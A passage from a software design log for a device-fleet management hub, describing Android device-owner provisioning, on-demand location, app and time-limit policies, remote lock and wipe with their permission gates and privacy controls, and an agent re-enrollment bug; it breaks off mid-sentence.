**Reported on every heartbeat, not change-only** — the one block here that is. It is a hundred
bytes and never changes in normal operation, and the hub writes only when the content differs.
Keeping the "have I sent this" state on the *hub* is what makes a device re-report itself after
a hub restores its database from a backup; an agent holding that flag would stay silent, and
the machine would be silently ungated until somebody reinstalled it. `reported_at` therefore
means "when this capability set first appeared", not "when we last heard from this machine" —
liveness already has an answer, and a second, subtly different one is how a page ends up
showing two disagreeing "last seen" values.

### Rejected alternatives

- **Inferring the platform from `os_caption`.** `normalize_os` is a deliberately fuzzy
  *display* bucketer over a string a remote machine chose. An enforcement decision must not
  hang off a substring of that. The `android` OS bucket added alongside this is for the
  Dashboard tally and nothing else.
- **Extending `MIN_*_AGENT` with a per-platform table.** It would put the same
  version-means-ability assumption behind a bigger lookup, still in JavaScript, still invisible
  to every scheduler.
- **Letting an operator override a capability in the console.** There is no write surface here
  at all: a capability is something a machine reports about itself, and an override would be a
  way to tell the hub that a phone can run a script.
- **Storing an unreported list as `[]`.** The NULL/empty distinction *is* the absent-report
  rule, which is why the columns are nullable and why a test asserts the stored shape directly
  — a migration adding `DEFAULT '[]'` would pass every behavioural test on a fresh row and
  silence the entire existing fleet.

### Open parameter

Whether the Windows and Linux agents should report capabilities too. Nothing needs it — they
are unknown, which permits everything, which is correct — but it would let the console hide
what an agent is genuinely too old for instead of computing it from a version, and retire the
`MIN_*_AGENT` constants one at a time. That is a Windows-agent release, so it waits.

---

## 🚧 Android device-owner provisioning · hub 1.99.0 · `provisioning.py` / `provisioning_web.py`

Phase A of #23. The hub draws a QR; a technician scans it at a factory-reset Android device's
setup wizard; the device downloads the agent, verifies its signature, installs it, hands it
device ownership, points it at this hub and enrols it. **Built, and deliberately not yet
validated on hardware** — see *Not done* below.

**Everything about this feature is shaped by one fact: a device owner is a one-way door.** It
can only be taken before any account exists on the device, there is no API to grant it later,
and there is no supported way to move it to another app. So the failure mode of a wrong field
is never "the QR did not work" — it is "the QR did not work, and the device has already been
factory reset". A payload missing a field still encodes, still scans, and fails several minutes
later with everything on that device gone.

Hence the two decisions that shape the module:

- **`build_payload` is all-or-nothing.** An unconfigured hub answers 409 with the field that is
  missing and the command that produces it. There is no preview-with-placeholders mode, because
  a placeholder payload scans.
- **The admin component name is a constant on both sides, not a setting.** The agent pins its
  receiver's class name explicitly (`FleetDeviceAdminReceiver.ComponentClassName`) rather than
  letting .NET Android generate the usual `crc64…` mangled name, whose hash can change between
  builds. A printed QR naming a component no build carries is a wipe with no way back, and a
  setting would let the two drift — discovered only on a device already reset.

**One scan provisions AND enrols.** The hub URL and the fleet's enrollment secret ride in
`PROVISIONING_ADMIN_EXTRAS_BUNDLE`, which the agent already reads as managed configuration.
Without them a device comes up managed, reporting telemetry, and silently accepting no commands
— exactly the state the agent's setup screen was rewritten to make visible. That is also why the
gate is **`manage_settings`**: the endpoint hands out `AGENT_ENROLLMENT_SECRET`, so it belongs
with the capability that can already read the hub's configuration, not with `issue_commands`,
which is what somebody reaches for by reflex. Every fetch is audited at security level with the
secret redacted out of the row — a copy there would put the fleet's shared secret in front of
everyone holding `view_audit_log`.

**Four device-owner powers are declared, one is taken.** `device_admin.xml` declares
`force-lock`, `limit-password`, `reset-password` and `wipe-data` now, before any of them is
used, because a device owner cannot be re-prompted: a policy discovered missing at phase H may
cost a factory reset to add, and these devices are wiped by hand, one at a time. The only power
actually taken today is `setUserControlDisabledPackages`, which stops a person force-stopping
the agent from the app info screen. **It is not a fix for the OEM power-manager problem** —
those killers run inside the system and do not go through that path.

**The degradation contract.** Everything that needs device ownership asks `DeviceOwner.IsManaged`
first and returns "this device is not fully managed" rather than throwing. Without it a
sideloaded build answers a lock or a suspend with a SecurityException that an executor turns
into "executor error: …", which reads in the console exactly like broken hardware.

### The hub hosts the APK · hub 1.107.0 · `apkhost.py`

Added after the phase was built, and it removes the three manual steps that stood in front of
it. The APK used to be hosted by the operator somewhere else, and two fields were typed in:
a URL, and a signature checksum produced by running `apksigner verify --print-certs` and
converting the hex digest it printed. That middle step is the one that produces a wiped device:
a wrong checksum is 43 characters of valid base64url, it saves without complaint, the code
scans, and the wizard rejects the download minutes later. **A field nobody has to fill in cannot
be filled in wrongly**, so the two settings are gone rather than kept as a fallback.

**The checksum is read out of the APK's own signing block**, in about eighty lines of `struct`
unpacking with no ASN.1 parsing and no new dependency. The certificate is stored as a
length-prefixed DER blob and the checksum is a hash of exactly those bytes, so the parser walks
lengths and never decodes a certificate. What it refuses rather than guesses about: an APK with
no signing block (v1-only or unsigned), one with two signers, and one whose v2 and v3 blocks
name different certificates. Each of those would otherwise produce a plausible checksum.

**The v3 trap is worth writing down.** A v3 block's signed data continues past the certificate
list with a bare `minSdkVersion` and `maxSdkVersion` — plain uint32 values, not length-prefixed
elements. A reader that keeps walking treats `maxSdkVersion` (0x7FFFFFFF) as the next element's
length; an unchecked one slices past the end of the buffer, gets whatever is left and carries
on. It has its own test, because it is the shape that reads correctly right up until it does
not.

**The download URL carries a random token and the route has no gate**, which it cannot: the
setup wizard has no session, no agent token and nothing to enrol with, because it is downloading
the app that would later enrol it. The token is looked up rather than joined to a path, so the
route can only ever serve the one digest recorded as hosted. It is anti-enumeration and a
revocation handle rather than a boundary, and `SECURITY.MD` says so — the file is a signed
release binary with no fleet data in it.

**One row, enforced by `CHECK (id = 1)`.** A fleet has one agent APK for the same reason it has
one signing key. Uploading replaces, and mints a new token, so codes printed from the previous
APK stop resolving rather than pointing at a file that is gone.

### Rejected alternatives

- **A content-addressed download path** (`/provisioning/apk/<sha256>.apk`) instead of a token.
  Simpler, and wrong twice: the digest is not a secret, since anyone holding the APK can compute
  it, and the URL cannot be rotated — re-uploading identical bytes reproduces the same path, so
  there would be no way to kill a code somebody photographed.
- **`PROVISIONING_DEVICE_ADMIN_PACKAGE_DOWNLOAD_COOKIE_HEADER`**, which would let the download be
  gated behind a real header. It adds bytes to a payload that already lands near QR version 18,
  and a header the wizard sends wrongly is undiagnosable on a device that has already been
  wiped — whereas a token in a URL can be tested with `curl` before anybody resets anything.
  Named here as the upgrade path if the trade changes.
- **A `provisioning.serve_apk` toggle** beside Remove. It would create a state where a record
  exists, the console says an APK is hosted, and the QR points at a route that answers nothing.
  Remove is the off switch.
- **A version history or rollback list.** Two hosted APKs is a fleet with two identities, and the
  only thing that could then choose between them is whichever row a query sorted first.
- **Extracting the package and version name from the APK** for a caption. That needs a
  binary-AXML parser for `AndroidManifest.xml`, which is a real parser for a label.
- **Sharing `packages.blob_root`**, which would have been free. `packages.delete_blob_if_orphaned`
  decides orphanhood from `package_sources` alone, so an APK in that tree is a file no packages
  row points at — nothing sweeps today, and the day something does it would be a fleet-wide
  deletion of the file every new device downloads.
- **Reusing `deploy.max_upload_mb`** as the size cap. It is rendered under Deploy and belongs to
  Windows installers; an operator lowering it for those would silently start refusing agent APKs
  on a page they were not looking at.
- **Wi-Fi credentials in the QR**, which the phase plan called for. There is no secret-typed
  setting, `settings` is rendered into a form and partly shipped to agents, and the only secret
  store is the master-key-wrapped file the BIOS password uses. A QR shown on a console screen —
  and often printed and taped to a bench — should also not be a photographable network
  credential. The setup wizard asks for Wi-Fi itself, once. **Open parameter**: if this changes,
  the PSK goes in the secret file, never in `settings`.
- **Making the admin component a setting**, for the drift reason above.
- **Allowing an `http://` APK URL** for a lab, the way `AgentConfig.Configure` does for a hub
  URL. That one is typed by somebody who owns the machine; this one is fetched by a device with
  no configuration of its own and installed as the fleet's device owner. The signature checksum
  makes a tampered download fail rather than take over, so plain HTTP is not fatal — it is a
  downgrade with no upside, and a hub that allowed it would allow it forever.
- **`qrious` for the encoder** (GPL-3.0; nothing else here is copyleft), and the encoder's own
  `createSvgTag`/`createImgTag` helpers — `provisioning.js` paints a canvas from `isDark()`
  instead, which keeps `innerHTML` off a page that renders an operator-supplied file name.

### Not done

**The flow has never been run.** The only Android device available is a personal phone with
data on it, and provisioning requires a factory reset — so the one step this phase's plan put
first ("validate the entire QR payload on a scratch device before writing any policy code")
is the step that could not be taken. What *is* verified: the three provisioning components
(`FleetDeviceAdminReceiver`, `GetProvisioningModeActivity`, `PolicyComplianceActivity`) are
present in the built manifest with the right actions, `BIND_DEVICE_ADMIN`, `exported`, the
`DEFAULT` category and the `android.app.device_admin` metadata; the payload and its refusals
have 46 tests; the routes and their gating have 32.

`ACTION_GET_PROVISIONING_MODE` and `ACTION_ADMIN_POLICY_COMPLIANCE` are both mandatory from
API 29 and a DPC missing either does not provision at all — which is exactly the class of
mistake that costs a second wipe to find. **Do not scan a code from this page at a device
whose contents matter until it has been run once on a scratch device.**

---

## 🚧 On-demand device location · hub 1.100.0 · `location.py` / `location_web.py`

Phase B of #23. An operator asks a device where it is; the device answers, tells the person
holding it who asked, and the hub files the answer. **Built and tested end to end in software;
not yet exercised on hardware.**

**On demand only, and that is the design rather than a first step.** Nothing polls. The only
history that exists is a history of when somebody asked, which is a different and much smaller
thing than a travel history.

### The capability is the whole feature

`locate_device` is its own capability, and **not** a reuse of `ISSUE_COMMANDS`. That breaks the
house precedent deliberately: wake, the Processes card and the file explorer all reuse it, each
on the argument that the action is less dangerous than the SYSTEM shell that gate already
grants. The argument holds because all three act on a **machine**. This one acts on a **person**
— "may reboot a PC" must not silently mean "may find out where an employee is", and folding it
in would have handed location, on the day it shipped, to the whole helpdesk.

**A capability is only real if there is no other door**, and there were two:

- `POST /api/fleet/commands`, gated on `ISSUE_COMMANDS`, now refuses `locate_device`. It is the
  only entry in that refusal list justified by a *capability* rather than by params that would
  be stale on replay.
- A saved **favorite** is replayed through that same endpoint, so `locate_device` is
  unfavoritable for the same reason.

Both refusals are invisible from outside — a hub with either hole behaves identically until
somebody notices a technician has been locating phones — so both are asserted in
`tests/test_location_web.py`.

### Decisions

- **Three outcomes, kept apart**: `located`, `unavailable` (the device answered and had no fix,
  with the reason it gave) and `no_answer` (the command failed or expired). They send an
  operator to three different places, and collapsing any pair is the tidy-looking change that
  costs an afternoon. "No fix" is a **success** at the agent, on the same reasoning as
  `ShowMessageExecutor`'s `no_session`: a failure is indistinguishable from a network problem.
- **No request lifecycle of its own**, unlike `wake.py`. A wake needs one because delivery is a
  relay through a third machine and success is confirmed by the target's later check-in; a
  locate is one command to one device with one answer, so the command queue already models
  every state it has. The retention tick sweeps locates that expired unanswered, because this
  is a feature with no scheduler of its own.
- **`stale` is carried end to end** and the console must show it. A last-known position two
  hours old rendered as current is somebody driving to where a phone used to be.
- **The disclosure fires before the fix is taken, and whether or not one is found.** A
  notification only on success would make a failed locate the quiet way to check whether
  somebody's phone is switched on.
- **Retention is a privacy control**, not a disk-space one: the table is tiny and would never
  need pruning for size. `data.location_retention_days` defaults to 30 and is meant to be turned
  down. `forget_machine` erases a device's history immediately — unlike patch outcomes and
  backup manifests, which survive deletion because they are facts about an update or an archive.

### Rejected alternatives

- **`FusedLocationProviderClient`.** Better indoors, and the first Google dependency in a repo
  that vendors nothing from Google: a large transitive binding graph plus a hard requirement
  that Play Services is present and current, which fails on de-Googled builds and on exactly the
  cheap tablets a fleet buys by the dozen.
- **`ACCESS_BACKGROUND_LOCATION`.** Still out of scope. The agent reaches location with the
  screen off by promoting its foreground service to include the `location` type for the length
  of one request and demoting immediately after — a narrower thing to hold than a standing grant
  to follow a device, and one the system shows an indicator for.
- **Taking the first fix that arrives.** That is always the network one: about a second, with a
  radius of several hundred metres, while GPS takes tens of seconds and lands inside ten. For
  "find this device" a kilometre-wide circle is often not an answer, so both providers are asked
  and the most accurate within the budget wins.
- **Letting the hub name the provider.** The device is the only thing that knows what it has.
  The command's only param is a time budget; the answer carries the provider and accuracy.

`SECURITY.MD` gained a **personal-data inventory** in this phase — what is collected, from whom,
why, where, for how long and who can see it — plus the explicit note that FleetHub cannot supply
workforce notice on a deploying organisation's behalf.

### The permission was never asked for, and that is now fixed

Phase B shipped a manifest that declares `ACCESS_FINE_LOCATION` and `ACCESS_COARSE_LOCATION`, a
reader that checks them correctly, and nothing anywhere that ever **requested** them. A
dangerous permission is withheld until somebody says yes at runtime, so every locate in the
fleet would have answered `unavailable` with "the location permission has not been granted on
this device" -- a true sentence, filed as an ordinary status, that reads in the console like a
device somebody deliberately locked down rather than a feature nobody finished. Nothing would
have caught it before the hardware pass: there is no assertion a workstation can make about a
grant that only a device performs.

Two doors, because the fleet has two kinds of device:

- **Fully managed**: the agent grants itself through `setPermissionGrantState` on the first
  locate. Rejected alternative: granting it in `DeviceOwner.ApplyBaseline` at every service
  start, which would take a location permission on devices nobody ever locates -- the same
  reason that method takes only one power today.
- **Everything else**: a **Grant location** button and a permission line on the setup screen.
  Rejected alternative: prompting automatically on launch, the way the notification permission
  is. A refused notification costs a status display; a refused location costs the feature, and
  Android makes the second refusal final.

Rejected in both cases: gating the `locate` capability on the permission, so the console's
Locate button would disappear on a device that has not granted it. The button would then appear
and vanish as somebody toggles a system setting, which reads as a broken console -- and the
device answering "here is why not" is the design this phase already committed to.

`ACCESS_BACKGROUND_LOCATION` is still not requested, and is now asserted absent by a test
(`AndroidManifestPermissionTests`), because it is the permission a well-meaning fix reaches for
the first time a locate comes back empty from a phone in a pocket.

### Not done

No console UI yet: that is phase C (a fold on the machine page and a fleet map over
`GET /api/location/fleet`). Today this is an API, a capability and storage, with 56 model tests
and 41 route tests. **Nothing here has been run against a real device**, so the parts that can
only fail on hardware are untested: whether the foreground-service promotion is accepted, what
the OEM's location settings actually report, how long a cold fix really takes on the pilot
phone, and whether either half of the permission grant above works -- neither the device-owner
grant nor the setup screen's dialog can be exercised without a device.

---

## 🚧 The device map · hub 1.101.0 · `map.html`, `location-map.js`

Phase C of #23, and the first phase an operator can see. Two views over the data phase B
already stores: a **Location fold** on the machine page (last known fix, a Locate button, and
the history of who asked) and a **fleet map** at `/map` showing every device in scope that has a
known position.

**A last-known-position map, and the page says so.** Nothing is live. Each point is where a
device was the last time somebody asked, which for most devices is never. A map that looked
live would be read as live, so the age of every fix is on screen, stale fixes are drawn in a
different colour, and the page's own intro line says no device is tracked.

**The map never claims more precision than the fix had.** The accuracy radius is drawn as a
real circle in metres beside the point — a fix that might be a kilometre wide looks a kilometre
wide — and a radius the device did not state is not drawn at all rather than assumed. The
coordinates are always shown in full, because they are what somebody pastes into their phone
before walking out of the door.

**The fold is hidden, not disabled, on a device that cannot locate.** Every Windows PC reports
no `locate` feature, and F.1's asymmetry makes that a "no" rather than an "unknown" — so the
card is absent rather than permanently dead on several hundred machine pages.

### Decisions

- **`L.circleMarker`, and therefore no `vendor/images/`.** Leaflet's default marker pulls three
  PNGs through a path-guessing heuristic in its CSS. Circle markers need none of that and are
  the better fit anyway: the accuracy circle is the honest thing to show, and a pin cannot
  express it. `static/vendor/README.md` records the absence so a 404 is never mistaken for a
  missing file.
- **Tiles are the one deliberate exception to the isolated-LAN claim.** They are content rather
  than code, requested only by an operator's browser and only on a page showing a map, and
  `map.tile_url` exists so an air-gapped site can point at its own server. Blank it and the map
  draws points on a hatched empty ground and says so — a supported configuration, not a broken
  one.
- **The tile config is served with the fixes, not from `/api/settings`.** That is a gate
  decision: settings needs `manage_settings`, a map needs `view`, and an operator who may see
  where a device is must be able to see it on something.
- **`invalidateSize()` on the fold's `toggle`, deferred a frame.** Leaflet measures its
  container once, at construction: one built inside a closed `<details>` is zero pixels tall
  forever. The deferral is not superstition — `toggle` fires while the browser is still laying
  the newly-open content out, so a synchronous measure reads the size it had a frame ago, which
  is exactly the zero this call exists to correct. The same defect `machine.js` already handles
  for Chart.js.

### Rejected alternatives

- **Drawing it ourselves.** A static image with dots positioned by an equirectangular
  approximation works until somebody needs to zoom, and then it is a mapping library with none
  of the corner cases handled.
- **`qrious`-style convenience libraries for the map** — specifically **`qrious`'s neighbour
  `leaflet-providers`** and any other add-on. One vendored file is a dependency; a stack of them
  is a build step waiting to be asked for.
- **A live-refreshing map.** There is nothing to refresh: a position only changes when somebody
  asks for one. A refresh loop would either show the same fix forever or imply the console was
  watching.

---

## 🚧 App inventory · hub 1.102.0 · `apps.py` / `apps_web.py`

Phase D.1 and D.2 of #23: the change-only inventory pipeline the Android agent has never had,
and the first thing carried on it — what is installed on the device.

**The inventory is what makes an app policy writable by a human.** Blocking an app means naming
a package, and nobody knows package names. Without a list to pick from, the policy editor of
D.3 would be a text box that punishes a typo with silence: a package that is not on the device
is simply not suspended, and nothing anywhere says so.

### D.1 — the pipeline

Ported from the Windows agent's five `*Reporter` classes, but written **once** rather than
copied, because it is a pattern with three separate ways to be quietly wrong:

- **A block is not "sent" until a heartbeat has actually succeeded.** This is one step stricter
  than the Windows original, deliberately. There, `TakeIfChanged` records the hash as it hands
  the payload over — so a heartbeat that fails a second later leaves the agent convinced the hub
  has it, and because the next scan finds the same content the block is never re-sent until it
  changes again. One network blip costs a report, and the symptom is a stale inventory with
  nothing anywhere saying so. Here the payload stays pending until the heartbeat returns 2xx.
- **The payload is an OBJECT wrapping the list, and "became empty" is a change like any other.**
  A device that has had everything uninstalled has to be able to say so, and any truthiness
  check between the agent and the table makes that the one report that can never arrive. The
  hub tests the key with `is not None`. That is `PatchInventoryReporter`'s lesson, inherited
  rather than re-learned.
- **Reading happens on its own loop.** Enumerating every package walks the whole device, and the
  hub's offline window is 90 seconds — a multi-second read in front of the heartbeat would
  flicker a healthy device offline for the crime of having a lot of apps. `AgentLoops` gains a
  fourth loop; each source states its own refresh interval and the loop only asks who is due.

### D.2 — the inventory

`AppInventoryReader` reports every package including system ones, with a `system` flag, plus
`enabled` and `suspended` **read back from the framework**. The last two are the point:
`setPackagesSuspended` returns the packages it could NOT suspend, and a policy reported as
applied while three of its targets are still running is worse than no policy. The console will
compare intent against this table, so this table is never written from intent.

**`QUERY_ALL_PACKAGES` is still not requested**, and the manifest's note saying so is rewritten
rather than deleted: the console does ask this question now, but a device owner is exempt from
Android 11's package-visibility restriction. Requesting it would buy an inventory on *unmanaged*
devices at the cost of a broad, Play-policy-flagged permission on every device — and the
unmanaged case is exactly the one where a partial list is the honest answer.

### Rejected alternatives

- **User-installed apps only.** Shorter and much less useful: the apps a helpdesk is asked to
  restrict most often — the browser, the store, the camera — ship with the device. The console
  hides system apps by default instead, with a checkbox, which is a display decision rather than
  a collection one.
- **Storing what a policy asked for and calling it the state.** That is the failure the whole
  `suspended`/`enabled` pair exists to prevent.
- **Believing a malformed report.** The app set is replaced on every report so an uninstalled
  app disappears, which means a payload whose `apps` is not a list would empty a good inventory
  in one heartbeat. An empty LIST is honoured; an absent or non-list one is ignored. Exactly
  `wake.record_network`'s reasoning, which had the same shape and the same hazard.

### Not done

Blocking is the next phase (D.3/D.4): a policy model, a `device_policy` heartbeat block, the
agent-side never-suspend list and the dead-man switch. Nothing here has been run against a real
device — see the hardware-validation table below.

---

## 🚧 App policy · hub 1.103.0 · `policy.py` / `policy_web.py`

Phase D.3 and D.4 of #23: deciding which apps a managed device may run, and making a device
actually do it. **The first thing in this product that can make a device less useful to the
person holding it**, which is what shapes every decision below.

**Its own pair rather than more of `apps.py`, and that split is the important one.** `apps.py`
holds what the DEVICE says is installed — reported, replaced wholesale, never written by an
operator. `policy.py` holds what an OPERATOR says is allowed. Keeping them apart is what makes
compliance answerable: the console compares one against the other, and a module owning both
would be one edit away from writing the device's own report from the policy meant to change it.

**Resolved to a flat list per device; the device is never given a rule engine.** Precedence,
overlap and mode all happen in the hub where they can be previewed. Blocklists union;
allowlists **intersect**, because each says "only these" and a union would let a second one
quietly widen the first.

### The four things that keep a phone usable

- **The never-suspend set**, enforced by the agent independently of the hub. The launcher, the
  settings app, the dialer, the emergency app, the system UI, the package installer — and the
  agent itself, which is the one failure with no route back, because the channel that would
  carry "stop" is the thing that got suspended. The hub holds a copy so the console never
  offers a policy it knows will be partly refused, but that copy is *advice* and the agent's is
  *enforcement*: a hub that is compromised, misconfigured or simply newer cannot brick a device.
- **The dead-man switch.** A device that stops hearing from its hub lifts everything after
  `policy.max_age_seconds` (7 days), on its own. Deliberately one-way: the hub can make a device
  more restricted only while it can reach it. Measured from the last *confirmation* rather than
  first receipt — anchoring on receipt would expire a policy the hub has been re-affirming every
  ten seconds for a week. Persisted, so a process kill resumes the clock instead of restarting
  it, which would otherwise mean a device whose hub went silent a month ago enforcing forever,
  one kill at a time.
- **An empty document is sent, never silence.** "No policy applies" resolves to `blocked: []`.
  Sending nothing would leave a device enforcing what it had, with the console showing no policy
  and nothing to explain the app that will not open. That is the release valve for the whole
  feature, and it is asserted through the real endpoint in both directions.
- **An allowlist with no inventory yields nothing, not everything.** Backwards, that suspends
  every app on a device the hub has not finished learning about — which is exactly the
  freshly-enrolled one.

### Other decisions

- **`setPackagesSuspended`, not `setApplicationHidden`.** Suspension leaves the icon in place,
  greyed, with the system's own "paused by your organisation". Hiding makes an app vanish, which
  reads as uninstalled and ends in a ticket or a factory reset. Hiding stays available for a
  future kiosk mode; it is not the default.
- **The refused list is plumbed all the way back.** `setPackagesSuspended` returns what it could
  not suspend, and a policy reported as applied while three targets are still running is a
  compliance answer that is confidently wrong. Compliance is therefore three views — intent, the
  device's claim, and its own inventory — because the interesting failures are where they
  disagree.
- **Saving is gated on previewing**, and any edit invalidates the preview. Friction on purpose.
  The preview answers per device rather than as a fleet total: "14 apps" reads as small, "14 apps
  on this phone, including the camera" does not.
- **`MANAGE_DEVICE_POLICY` is a new capability**, on the argument `MANAGE_RULES` already makes:
  a policy is not a setting but a standing instruction applied with nobody present.
- **The agent un-suspends only what IT suspended.** A device may have been suspended by another
  DPC in its past or by a vendor tool; lifting those would be this agent quietly taking
  ownership of decisions nobody asked it to make.

### Also in this phase

`AndroidResourceXmlTests` — every XML file in the Android project is parsed by the Core test
run. XML forbids `--` inside a comment and this repo's house style puts double hyphens in prose
by reflex; that single mistake had cost **six** Android builds by the time it was written, each
one ninety seconds to discover a typo, reported as an MSBuild stack trace naming a generated
copy. The same check now runs in 200 ms with no SDK, no workload and no device.

### Not done

`setApplicationHidden` as an explicit kiosk mode. Nothing here has been run against a real
device.

---

## 🚧 Time restrictions · hub 1.104.0 · `usage.py` / `usage_web.py` + `policy.py`

Phase E of #23: blocked hours and daily screen-time budgets, riding the same `device_policy`
channel phase D built.

**The rules travel; the device decides.** A curfew depends on what time it is where the device
is, and a budget on how much the device has been used today. The hub has neither fact promptly,
so it resolves the *rules* into the document and the agent evaluates them every minute, whether
or not anything is reachable. A phone at 22:00 on a train with no signal still has a bedtime.
Resolving curfews hub-side would have been simpler and would have produced a fleet that enforces
its bedtime only while online, which is the opposite of what a curfew is for.

**The document version had to cover the schedule.** Editing a curfew changes nothing about the
blocked list, so a version hashed over `blocked` alone would leave every device holding the old
schedule until something unrelated changed — with the console showing the new curfew and the
device enforcing the old one. There is no error anywhere in that failure, which is why it is
asserted through the real endpoint.

**Windows and budgets both apply, and nothing is reconciled.** "No TikTok after 22:00" and
"sixty minutes a day" both hold; whichever bites first is the answer. Combining them would mean
inventing a precedence nobody asked for. The single exception is a duplicate budget on the same
package, where a union has no meaning: the smaller number wins.

**A week starts on Monday, as an index, on the wire.** A locale-dependent first day would put a
Sunday curfew on a Saturday for half a fleet, silently. The wrapped window — an end before its
start — is the ordinary bedtime rule rather than an error, and its morning half belongs to the
day *after* the one it names; getting that wrong lifts a curfew at midnight, which is exactly
when it matters and when nobody is watching.

**Clock tampering is answered with the Device Owner, not with cleverness.** The agent enforces
automatic time (`setAutoTimeEnabled`), so trusting the device's local clock is defensible rather
than naive. Where that cannot be applied the log says so in as many words: the schedule still
holds, against a clock the user can move.

### Usage, which is the part that needed care

Screen-time budgets have to be checked against something, and that something is a record of what
a person did with their evening. It is inventoried in `SECURITY.MD` alongside location, with the
same treatment: `view` **plus** machine scope to read, `data.usage_retention_days` (14 days, and
meant to come down) to keep, and **no fleet-wide endpoint at all** — the app inventory has one
because a policy author must pick a package from somewhere, and the question a fleet-wide usage
view would answer is "who spends the most time on their phone".

Pruning compares the **device's own local day**, not a hub timestamp: a device in a timezone
ahead of the hub would otherwise have its current day pruned out from under it. Reports **merge**
by day rather than replacing the machine's rows — the opposite of the app inventory, and the
mistake a copy of that neighbour would make, because a device reports only today and a replace
would erase a week's history the moment a phone came back from a drawer.

**`PACKAGE_USAGE_STATS` is an appop, and a Device Owner cannot grant it.** That was the phase's
one real surprise. `setPermissionGrantState` covers dangerous runtime permissions; usage access
is a special-access screen somebody has to open by hand, once, per device. Assuming otherwise
would have shipped a fleet where every budget silently never fired — "nothing was used" and "I
was not allowed to look" are the same zero. So the agent detects the state, reports it as a
`usage_access` capability, shows it on the device's own setup screen with a button that opens
the right settings page, and the console says which devices need somebody to walk over. Blocked
hours are unaffected: they need a clock, not a ledger.

### Not done

No console chart for usage — a table of days and a table of apps, because the question an
operator arrives with is "how long", not "what shape". Nothing here has been run against a real
device.

---

## 🚧 Remote lock and remote wipe · hub 1.105.0 · `wipe.py` / `wipe_web.py`

Phase H of #23, and the only action in this product with no undo.

**Two commands, deliberately unequal, and the friction is all on one of them.** `lock_device`
locks the screen and is undone by the person holding the device with their own PIN; it is one
click, because the case it exists for is a phone left in a taxi and seconds matter.
`wipe_device` is a factory reset, so it sits behind a second button, a typed machine name and a
confirmation dialog. Spreading the friction over both would teach people to type past it, which
is worse than having none on the lock.

**The typed-name confirmation is on the SERVER**, in `wipe.confirm_wipe`. A confirmation that
lives only in the console stops an operator and does not stop a script, a copied curl command,
or a second console written later -- and this is the one endpoint where those must not be a way
around the pause. The comparison is exact and case-sensitive: `PHONE-1` and `phone-12` are two
devices, and the whole value of the step is that it cannot be passed by somebody who is not
looking at the name in front of them.

**One capability for both, and it is not `issue_commands`.** The argument that keeps wake, the
processes card and the file explorer under that gate -- each is less dangerous than the SYSTEM
shell it already grants -- is true of a reboot and false of an erase. Lock and wipe share
`wipe_device` because anybody trusted with the second is trusted with the first, and a
`lock_device` capability nobody would ever grant alone is a row in the permissions UI that only
adds noise.

**Four doors, three of them closed.** `wipe_web.py` is the only way in. `/api/fleet/commands`
refuses both types by name (its gate is `issue_commands`, which the whole helpdesk has),
`_validate_favorite` refuses to save one, and `RULE_FORBIDDEN_COMMANDS` refuses to let a rule
issue one -- the worst of the three, because a rule fires with nobody present. Closing the rules
door also closed the same hole for `locate_device`, which phase B had left open: a rule could
have located a device without the capability that exists to keep that apart from a reboot
button.

**The audit row is written before the command exists.** A wipe that is issued and then fails to
be recorded is the one ordering that cannot be reconstructed afterwards: the device is gone and
the trail never mentions it. Recording an intent that then failed to queue is the harmless
direction of the same mistake, and it is visible -- the row has no command id.

**The agent answers BEFORE it erases itself.** `wipeData` does not return, so an executor that
called it inline would leave a command claimed and unanswered forever, beside a machine that
stopped reporting -- indistinguishable from a flat battery. The executor answers "the wipe has
started", the command loop posts that result, and the erase fires ten seconds later. Nothing
depends on the device surviving the delay.

**A request table of its own**, which location.py deliberately does not have. The reason is
peculiar to this feature: the answer never comes back. A wiped device does not heartbeat again
and does not exist to be asked, so its command row would sit at "sent" forever. The request row
is the only thing that can say "wiped on the 9th, by X" about a device that will never speak
again.

**`reset_protection` is per device, not a hub setting.** Leaving Android's factory-reset
protection on means the wiped device cannot be set up again without the account that was on it:
theft protection when the device was stolen, a self-inflicted brick when it was a company
handset with an ex-employee's account. Clearing it is the right default for company-owned
hardware and the wrong one for a stolen personal device, so the answer rides the command and the
console says in words which one it is sending.

### Not done

`resetPasswordWithToken` -- a one-time unlock code for a device whose holder is standing at a
helpdesk. The policy is declared in `device_admin.xml` and nothing uses it yet. Nothing in this
phase has been run against a real device, and a wipe must be tested only on a scratch one.

---

## ✅ Console gating · hub 1.106.0 · `machine-capabilities.js`

Phase F.2 of #23, and the half of F.1 that had nothing to hide until D, E and H existed.

F.1 made the hub stop *queueing* work a device cannot do. This makes the console stop *offering*
it. The Terminal, Backup, Firmware, Network and Files links and the Processes card had always
been drawn for every machine, because until capability reporting there was nothing to draw them
from: an agent's VERSION can say "too old for this yet", which is a sentence about time, and
cannot say "this device will never have a shell", which is a fact about the platform. On a phone
all six were the second kind, and clicking one produced a correct and useless refusal from the
agent's own dispatcher.

**Two questions, and the difference between them is the whole module.** `can(type)` asks whether
a machine may still be offered something the console has always offered -- silence means YES,
because every Windows agent in the field reports nothing and hiding Restart from all of them
would be a regression dressed as a feature. `claims(type)` asks whether a machine has explicitly
said it can do something NEW -- silence means NO, because a Wipe button on every Windows PC
because none of them has said otherwise is not a default anybody wants. The rule of thumb is
written down where the next person will need it: `can` for an action that predates capability
reporting, `claims` for one that does not.

**It is a courtesy, never a control.** Every route re-decides, and `create_command` refuses a
disclaimed command type whatever the console drew.

**And it says so rather than just shortening the row.** A toolbar with three buttons where the
last machine had six reads as a page that failed to load; one sentence naming the platform turns
it into a fact about the device.

`tests/test_machine_gating.py` pins the joins, because all three ways this can break are silent:
a `data-needs-command` naming a command type that does not exist hides nothing forever; a module
whose script tag comes before the shared report's finds no global and leaves its card absent,
which on a Windows PC looks exactly like correct behaviour; and swapping `can` for `claims` is
one word that either hides the Terminal button fleet-wide or shows a Wipe button fleet-wide.

---

## ✅ Agent re-enrollment after a machine is deleted · hub 1.112.0 · agent 3.37.x

Delete a machine from the console, reinstall the agent on that PC with the same enrollment
secret, and the console kept saying **not enrolled, telemetry only** — permanently, with
nothing in any log to explain it. Reported from the field, and it is worth writing down
because every part of it was working as designed.

The enrollment identity is a file (`agent.json`) in `%ProgramData%`, not in the install
directory, and the uninstaller deliberately leaves that tree alone so logs survive a
reinstall. `FleetClient.EnsureEnrolledAsync` short-circuits on "I have an agent_id and a
token" and never asks the hub whether either still means anything. `fleet.delete_machine`
does `DELETE FROM agents`. So the PC kept presenting a credential for a row that no longer
existed, got a 401 on every heartbeat, and dropped it on the floor — `HeartbeatAsync`
returned `false`, which is also what a network blip returns, logged at debug. Meanwhile
